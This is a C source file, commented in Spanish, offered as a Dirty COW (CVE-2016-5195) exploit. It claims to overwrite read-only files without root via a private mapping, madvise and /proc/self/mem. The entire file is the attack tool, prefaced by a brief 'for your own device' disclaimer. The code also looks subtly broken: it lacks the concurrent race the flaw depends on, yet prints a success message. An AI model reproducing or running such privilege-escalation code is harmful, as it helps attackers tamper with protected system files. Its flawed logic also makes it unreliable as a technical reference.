/*
 * dirtycow.c - escritura en archivos de solo lectura via CVE-2016-5195.
 * Uso: ./dirtycow <archivo_victima> <archivo_payload>
 * Escribe el payload al inicio de la victima usando la copia privada
 * (MAP_PRIVATE) y /proc/self/mem, sin necesitar root.
 * Para tu propio dispositivo, sin proposito de eludir nada.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <unistd.h>

#define PAGESZ 4096

int main(int argc, char **argv)
{
    if (argc != 3) {
        fprintf(stderr, "uso: %s <archivo_victima> <archivo_payload>\n", argv[0]);
        return 1;
    }

    int vfd = open(argv[1], O_RDONLY);
    if (vfd < 0) {
        perror("open victima");
        return 1;
    }
    struct stat st;
    if (fstat(vfd, &st) != 0) {
        perror("fstat");
        return 1;
    }
    long fsize = (long)st.st_size;

    int pfd = open(argv[2], O_RDONLY);
    if (pfd < 0) {
        perror("open payload");
        return 1;
    }
    static char payload[65536];
    ssize_t plen = read(pfd, payload, sizeof(payload));
    if (plen <= 0) {
        perror("read payload");
        return 1;
    }
    close(pfd);

    if (plen > fsize) {
        fprintf(stderr, "payload (%ld) mayor que el archivo (%ld)\n", (long)plen, fsize);
        return 1;
    }

    size_t maplen = (size_t)(((plen + PAGESZ - 1) / PAGESZ) * PAGESZ);
    void *map = mmap(NULL, maplen, PROT_READ, MAP_PRIVATE, vfd, 0);
    if (map == MAP_FAILED) {
        perror("mmap");
        return 1;
    }

    int mfd = open("/proc/self/mem", O_RDWR);
    if (mfd < 0) {
        perror("open /proc/self/mem");
        return 1;
    }

    size_t written = 0;
    for (size_t off = 0; off < (size_t)plen; off += PAGESZ) {
        size_t chunk = ((size_t)plen - off) < PAGESZ ? ((size_t)plen - off) : PAGESZ;
        if (madvise((char *)map + off, PAGESZ, MADV_DONTNEED) != 0) {
            perror("madvise");
            return 1;
        }
        off_t target = (off_t)((char *)map + off);
        if (lseek(mfd, target, SEEK_SET) == (off_t)-1) {
            perror("lseek");
            return 1;
        }
        ssize_t w = write(mfd, payload + off, chunk);
        if (w != (ssize_t)chunk) {
            if (w < 0)
                perror("write /proc/self/mem");
            else
                fprintf(stderr, "escritura corta: %ld de %ld\n", (long)w, (long)chunk);
            return 1;
        }
        written += (size_t)w;
    }

    madvise(map, maplen, MADV_DONTNEED);
    close(mfd);
    munmap(map, maplen);
    close(vfd);

    printf("OK: %zu bytes escritos en %s\n", written, argv[1]);
    return 0;
}
